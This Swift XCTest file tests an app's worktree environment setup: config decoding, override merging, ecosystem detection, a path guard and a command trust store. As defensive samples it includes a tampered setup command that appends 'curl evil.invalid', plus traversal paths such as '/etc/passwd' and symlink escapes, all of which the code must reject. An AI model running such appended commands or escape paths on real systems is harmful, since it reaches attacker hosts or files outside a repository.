import XCTest
@testable import Arvello

final class WorktreeEnvConfigTests: XCTestCase {
    private func makeTempDir(prefix: String = "arvello-env-config") throws -> URL {
        let dir = FileManager.default.temporaryDirectory
            .appendingPathComponent("\(prefix)-\(UUID().uuidString)")
            .arvelloResolved
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        return dir
    }

    private func makeDefaults() throws -> (UserDefaults, String) {
        let suite = "arvello-env-test-\(UUID().uuidString)"
        let defaults = try XCTUnwrap(UserDefaults(suiteName: suite))
        return (defaults, suite)
    }

    private func makeRepoID(_ path: String = "/tmp/arvello-sample-repo") -> RepoID {
        RepoID(location: .local, root: URL(fileURLWithPath: path))
    }

    // MARK: - 配置解码（含字符串简写与完整对象）

    func testDecodeShorthandAndFullObjects() throws {
        let json = """
        {
          "schemaVersion": 1,
          "autoPrepare": true,
          "copyFiles": [
            ".env",
            { "source": ".env.example", "target": ".env.local", "overwrite": true, "optional": false }
          ],
          "symlinkPaths": [
            ".venv",
            { "source": "vendor/bundle", "target": "vendor/bundle", "optional": false }
          ],
          "setupCommands": [
            "npm ci",
            { "name": "构建资源", "command": "npm run build", "timeoutSeconds": 120, "continueOnError": true }
          ],
          "teardownCommands": [
            "docker compose down"
          ],
          "lifecycle": {
            "staleDays": 21,
            "protectedBranches": ["main", "release"]
          }
        }
        """

        let config = try WorktreeEnvConfig.decode(from: Data(json.utf8))
        XCTAssertEqual(config.schemaVersion, 1)
        XCTAssertTrue(config.autoPrepare)
        XCTAssertTrue(config.hasExplicitSetupCommands)

        XCTAssertEqual(config.copyFiles.count, 2)
        XCTAssertEqual(config.copyFiles[0], WorktreeFileCopyRule(source: ".env", target: ".env", overwrite: false, optional: true))
        XCTAssertEqual(config.copyFiles[1], WorktreeFileCopyRule(source: ".env.example", target: ".env.local", overwrite: true, optional: false))

        XCTAssertEqual(config.symlinkPaths.count, 2)
        XCTAssertEqual(config.symlinkPaths[0], WorktreeSymlinkRule(source: ".venv", target: ".venv", optional: true))
        XCTAssertEqual(config.symlinkPaths[1], WorktreeSymlinkRule(source: "vendor/bundle", target: "vendor/bundle", optional: false))

        XCTAssertEqual(config.setupCommands.count, 2)
        XCTAssertEqual(config.setupCommands[0].command, "npm ci")
        XCTAssertEqual(config.setupCommands[0].timeoutSeconds, 300)
        XCTAssertFalse(config.setupCommands[0].continueOnError)
        XCTAssertEqual(config.setupCommands[1].name, "构建资源")
        XCTAssertEqual(config.setupCommands[1].timeoutSeconds, 120)
        XCTAssertTrue(config.setupCommands[1].continueOnError)

        XCTAssertEqual(config.teardownCommands.count, 1)
        XCTAssertEqual(config.teardownCommands[0].command, "docker compose down")
        XCTAssertEqual(config.lifecycle.staleDays, 21)
        XCTAssertEqual(config.lifecycle.protectedBranches, ["main", "release"])
    }

    func testDecodeEmptyVsExplicitEmptySetupCommands() throws {
        let omitted = try WorktreeEnvConfig.decode(from: Data("{}".utf8))
        XCTAssertFalse(omitted.hasExplicitSetupCommands)
        XCTAssertTrue(omitted.autoPrepare)
        XCTAssertEqual(omitted.lifecycle.effectiveStaleDays, 14)

        let explicitEmpty = try WorktreeEnvConfig.decode(from: Data(#"{"setupCommands": []}"#.utf8))
        XCTAssertTrue(explicitEmpty.hasExplicitSetupCommands)
        XCTAssertTrue(explicitEmpty.setupCommands.isEmpty)

        // 编码后再解码应保留显式空 setupCommands 语义。
        let roundTripped = try WorktreeEnvConfig.decode(from: explicitEmpty.encodedJSON())
        XCTAssertTrue(roundTripped.hasExplicitSetupCommands)
        XCTAssertTrue(roundTripped.setupCommands.isEmpty)
    }

    // MARK: - 合并优先级与计划构建

    func testMergePriorityAndExplicitSetupCommandsSuppressAutoDetect() throws {
        let (defaults, suite) = try makeDefaults()
        defer { defaults.removePersistentDomain(forName: suite) }

        let repoID = makeRepoID()
        let trustStore = WorktreeTrustStore(defaults: defaults)

        let project = WorktreeEnvConfig(
            autoPrepare: true,
            copyFiles: [WorktreeFileCopyRule(source: ".env.project", target: ".env", overwrite: false, optional: true)],
            symlinkPaths: [WorktreeSymlinkRule(source: ".venv")],
            setupCommands: [WorktreeCommandSpec(name: "项目命令", command: "make setup")],
            teardownCommands: [WorktreeCommandSpec(name: "清理", command: "make clean")],
            lifecycle: WorktreeLifecycleConfig(staleDays: 30, protectedBranches: ["main"]),
            hasExplicitSetupCommands: true
        )
        let localOverride = WorktreeEnvLocalOverride(
            autoPrepare: false,
            copyFiles: [WorktreeFileCopyRule(source: ".env.local-override", target: ".env", overwrite: true, optional: false)],
            setupCommands: [WorktreeCommandSpec(name: "本地追加", command: "echo ready")],
            staleDays: 7
        )

        let resolved = WorktreeEnvLocalOverrideStore.merge(
            projectConfig: project,
            localOverride: localOverride,
            defaultAutoPrepare: true
        )
        XCTAssertFalse(resolved.autoPrepare)
        XCTAssertEqual(resolved.copyFiles.count, 1)
        XCTAssertEqual(resolved.copyFiles[0].source, ".env.local-override")
        XCTAssertEqual(resolved.lifecycle.effectiveStaleDays, 7)
        XCTAssertEqual(resolved.lifecycle.protectedBranches, ["main"])
        XCTAssertEqual(resolved.setupCommands.map(\.command), ["make setup", "echo ready"])

        let detected = DetectedWorktreeEnvironment(
            ecosystems: ["Node.js (pnpm)", "Swift"],
            ignoredCopyFiles: [
                WorktreeFileCopyRule(source: ".env", target: ".env"),
                WorktreeFileCopyRule(source: ".npmrc", target: ".npmrc")
            ],
            setupCommands: [
                WorktreeCommandSpec(name: "安装 pnpm 依赖", command: "pnpm install --frozen-lockfile")
            ],
            detectedMarkerFiles: ["pnpm-lock.yaml", "Package.swift"]
        )

        let plan = WorktreeEcosystemDetector.buildPlan(
            config: resolved,
            detected: detected,
            repoID: repoID,
            trustStore: trustStore
        )
        XCTAssertEqual(plan.detectedEcosystems, ["Node.js (pnpm)", "Swift"])
        XCTAssertTrue(plan.requiresTrust)
        XCTAssertNotNil(plan.trustFingerprint)

        // 本机覆盖 .env 应覆盖自动探测和项目配置；.npmrc 仍保留自动探测项。
        let copySteps = plan.steps.compactMap { step -> (WorktreeFileCopyRule, WorktreePreparationStep.Source)? in
            if case .copyFile(let rule) = step.kind { return (rule, step.source) }
            return nil
        }
        let envStep = try XCTUnwrap(copySteps.first { $0.0.target == ".env" })
        XCTAssertEqual(envStep.0.source, ".env.local-override")
        XCTAssertEqual(envStep.1, .localOverride)
        XCTAssertTrue(copySteps.contains { $0.0.target == ".npmrc" && $0.1 == .autoDetected })

        // 项目显式声明了 setupCommands，不应静默叠加自动探测的 pnpm install。
        XCTAssertEqual(plan.commands.map(\.command), ["make setup", "echo ready"])
    }

    func testAutoDetectedCommandsIncludedWhenProjectHasNoExplicitSetupCommands() throws {
        let (defaults, suite) = try makeDefaults()
        defer { defaults.removePersistentDomain(forName: suite) }

        let resolved = WorktreeEnvLocalOverrideStore.merge(
            projectConfig: WorktreeEnvConfig(autoPrepare: true, hasExplicitSetupCommands: false),
            localOverride: nil
        )
        let detected = DetectedWorktreeEnvironment(
            ecosystems: ["Swift"],
            ignoredCopyFiles: [WorktreeFileCopyRule(source: ".env")],
            setupCommands: [WorktreeCommandSpec(name: "解析 Swift 依赖", command: "swift package resolve")]
        )
        let plan = WorktreeEcosystemDetector.buildPlan(
            config: resolved,
            detected: detected,
            repoID: makeRepoID(),
            trustStore: WorktreeTrustStore(defaults: defaults)
        )
        XCTAssertEqual(plan.commands.map(\.command), ["swift package resolve"])
        XCTAssertTrue(plan.requiresTrust)
    }

    func testLocalOverrideStorePersistence() throws {
        let (defaults, suite) = try makeDefaults()
        defer { defaults.removePersistentDomain(forName: suite) }

        let store = WorktreeEnvLocalOverrideStore(defaults: defaults)
        let repoA = makeRepoID("/tmp/repo-a")
        let repoB = makeRepoID("/tmp/repo-b")

        XCTAssertTrue(store.defaultAutoPrepare)
        store.defaultAutoPrepare = false
        XCTAssertFalse(store.defaultAutoPrepare)

        let overrideA = WorktreeEnvLocalOverride(autoPrepare: true, staleDays: 5)
        store.save(overrideA, for: repoA)
        XCTAssertEqual(store.load(for: repoA), overrideA)
        XCTAssertNil(store.load(for: repoB))

        store.clear(for: repoA)
        XCTAssertNil(store.load(for: repoA))
    }

    // MARK: - 生态探测优先级

    func testEcosystemDetectionPriority() {
        let node = WorktreeEcosystemDetector.detect(
            existingRelativePaths: [
                "pnpm-lock.yaml", "yarn.lock", "package-lock.json", "package.json",
                "uv.lock", "poetry.lock", "Pipfile.lock",
                "Package.swift", "Cargo.toml", "go.mod", "Podfile", "Gemfile.lock", ".gitmodules",
                ".env", ".env.local"
            ],
            ignoredFiles: [".env"]
        )
        // 只保留最高优先级锁文件对应的命令。
        XCTAssertEqual(node.setupCommands.map(\.command), [
            "swift package resolve",
            "pnpm install --frozen-lockfile",
            "uv sync",
            "cargo fetch",
            "go mod download",
            "pod install",
            "bundle install",
            "git submodule update --init --recursive"
        ])
        // 仅被 Git 忽略的文件才会进入默认复制列表。
        XCTAssertEqual(node.ignoredCopyFiles.map(\.source), [".env"])

        let npmOnly = WorktreeEcosystemDetector.detect(
            existingRelativePaths: ["package-lock.json", "package.json", "poetry.lock"],
            ignoredFiles: []
        )
        XCTAssertEqual(npmOnly.setupCommands.map(\.command), ["npm ci", "poetry install"])

        let bun = WorktreeEcosystemDetector.detect(
            existingRelativePaths: ["bun.lock", "package.json"],
            ignoredFiles: []
        )
        XCTAssertEqual(bun.setupCommands.map(\.command), ["bun install --frozen-lockfile"])
    }

    func testDetectWithRealGitChecksIgnoredFiles() async throws {
        let root = try makeTempDir(prefix: "arvello-detect")
        defer { try? FileManager.default.removeItem(at: root) }

        let git = try await GitClient.resolve()
        try await git.run(["init", "-qb", "main"], in: root)
        try ".env\n".write(to: root.appendingPathComponent(".gitignore"), atomically: true, encoding: .utf8)
        try "SECRET=1\n".write(to: root.appendingPathComponent(".env"), atomically: true, encoding: .utf8)
        try "PUBLIC=1\n".write(to: root.appendingPathComponent(".env.local"), atomically: true, encoding: .utf8)
        try "// swift-tools-version: 6.0\n".write(to: root.appendingPathComponent("Package.swift"), atomically: true, encoding: .utf8)

        let detected = await WorktreeEcosystemDetector.detect(in: root, git: git)
        XCTAssertEqual(detected.ecosystems, ["Swift"])
        XCTAssertEqual(detected.ignoredCopyFiles.map(\.source), [".env"])
        XCTAssertEqual(detected.setupCommands.map(\.command), ["swift package resolve"])
    }

    // MARK: - 路径守卫

    func testPathGuardRejectsUnsafePaths() throws {
        XCTAssertEqual(try WorktreePathGuard.validateRelativePath("./config/.env"), "config/.env")
        XCTAssertEqual(try WorktreePathGuard.validateRelativePath("a//b/.env"), "a/b/.env")

        XCTAssertThrowsError(try WorktreePathGuard.validateRelativePath(""))
        XCTAssertThrowsError(try WorktreePathGuard.validateRelativePath("   "))
        XCTAssertThrowsError(try WorktreePathGuard.validateRelativePath("."))
        XCTAssertThrowsError(try WorktreePathGuard.validateRelativePath("/etc/passwd"))
        XCTAssertThrowsError(try WorktreePathGuard.validateRelativePath("../secret"))
        XCTAssertThrowsError(try WorktreePathGuard.validateRelativePath("sub/../../secret"))
        XCTAssertThrowsError(try WorktreePathGuard.validateRelativePath("bad\0name"))
        XCTAssertThrowsError(try WorktreePathGuard.validateRelativePath("bad\nname"))
        XCTAssertThrowsError(try WorktreePathGuard.validateRelativePath("sub\\file"))
    }

    func testPathGuardBlocksSymlinkEscape() throws {
        let base = try makeTempDir(prefix: "arvello-guard")
        defer { try? FileManager.default.removeItem(at: base) }

        let repoRoot = base.appendingPathComponent("repo")
        let outside = base.appendingPathComponent("outside-secret")
        try FileManager.default.createDirectory(at: repoRoot, withIntermediateDirectories: true)
        try Data("secret".utf8).write(to: outside)
        try FileManager.default.createSymbolicLink(
            at: repoRoot.appendingPathComponent("escape"),
            withDestinationURL: outside
        )
        let inside = repoRoot.appendingPathComponent(".env")
        try Data("OK=1".utf8).write(to: inside)

        let resolvedInside = try WorktreePathGuard.resolveContained(relativePath: ".env", within: repoRoot)
        XCTAssertTrue(resolvedInside.path.hasSuffix("/.env"))
        XCTAssertThrowsError(try WorktreePathGuard.resolveContained(relativePath: "escape", within: repoRoot))
        XCTAssertThrowsError(try WorktreePathGuard.resolveContained(relativePath: "../outside-secret", within: repoRoot))

        // 中间目录是软链逃逸且末级文件尚不存在时，也必须拦截。
        let outsideDir = base.appendingPathComponent("outside-dir")
        try FileManager.default.createDirectory(at: outsideDir, withIntermediateDirectories: true)
        try FileManager.default.createSymbolicLink(
            at: repoRoot.appendingPathComponent("link-dir"),
            withDestinationURL: outsideDir
        )
        XCTAssertThrowsError(
            try WorktreePathGuard.resolveContained(relativePath: "link-dir/new-subdir/new.env", within: repoRoot)
        )
    }

    // MARK: - 命令信任指纹

    func testTrustFingerprintInvalidatesOnCommandChange() throws {
        let (defaults, suite) = try makeDefaults()
        defer { defaults.removePersistentDomain(forName: suite) }

        let store = WorktreeTrustStore(defaults: defaults)
        let repoA = makeRepoID("/tmp/repo-trust-a")
        let repoB = makeRepoID("/tmp/repo-trust-b")

        let cmds1 = [WorktreeCommandSpec(name: "安装", command: "npm ci")]
        let cmds2 = [WorktreeCommandSpec(name: "安装", command: "npm ci && curl evil.invalid")]

        XCTAssertFalse(store.isTrusted(repoID: repoA, commands: cmds1))
        XCTAssertTrue(store.isTrusted(repoID: repoA, commands: []))

        store.trust(repoID: repoA, commands: cmds1)
        XCTAssertTrue(store.isTrusted(repoID: repoA, commands: cmds1))
        // 不同仓库之间不共享信任。
        XCTAssertFalse(store.isTrusted(repoID: repoB, commands: cmds1))
        // 命令任意字符变动后指纹立即失效。
        XCTAssertFalse(store.isTrusted(repoID: repoA, commands: cmds2))
        XCTAssertNotEqual(
            WorktreeTrustStore.fingerprint(repoID: repoA, commands: cmds1),
            WorktreeTrustStore.fingerprint(repoID: repoA, commands: cmds2)
        )

        store.revoke(repoID: repoA)
        XCTAssertFalse(store.isTrusted(repoID: repoA, commands: cmds1))

        store.trust(repoID: repoA, commands: cmds1)
        store.trust(repoID: repoB, commands: cmds1)
        XCTAssertEqual(store.allRecords().count, 2)
        store.revokeAll()
        XCTAssertTrue(store.allRecords().isEmpty)
    }

    func testTrustStoreIsolatesSetupAndTeardownPhases() throws {
        let (defaults, suite) = try makeDefaults()
        defer { defaults.removePersistentDomain(forName: suite) }

        let store = WorktreeTrustStore(defaults: defaults)
        let repo = makeRepoID("/tmp/repo-trust-phase")
        let setupCmds = [WorktreeCommandSpec(name: "安装", command: "npm ci")]
        let teardownCmds = [WorktreeCommandSpec(name: "停止", command: "docker compose down")]

        store.trust(repoID: repo, commands: setupCmds, phase: .setup)
        XCTAssertTrue(store.isTrusted(repoID: repo, commands: setupCmds, phase: .setup))
        XCTAssertFalse(store.isTrusted(repoID: repo, commands: teardownCmds, phase: .teardown))
        // 同命令在不同阶段也不能串用信任。
        XCTAssertFalse(store.isTrusted(repoID: repo, commands: setupCmds, phase: .teardown))

        // 信任 teardown 后 setup 信任不应被覆盖。
        store.trust(repoID: repo, commands: teardownCmds, phase: .teardown)
        XCTAssertTrue(store.isTrusted(repoID: repo, commands: setupCmds, phase: .setup))
        XCTAssertTrue(store.isTrusted(repoID: repo, commands: teardownCmds, phase: .teardown))
        XCTAssertEqual(store.allRecords().count, 2)

        // 按仓库撤销会同时清除两个阶段。
        store.revoke(repoID: repo)
        XCTAssertFalse(store.isTrusted(repoID: repo, commands: setupCmds, phase: .setup))
        XCTAssertFalse(store.isTrusted(repoID: repo, commands: teardownCmds, phase: .teardown))
        XCTAssertTrue(store.allRecords().isEmpty)
    }
}
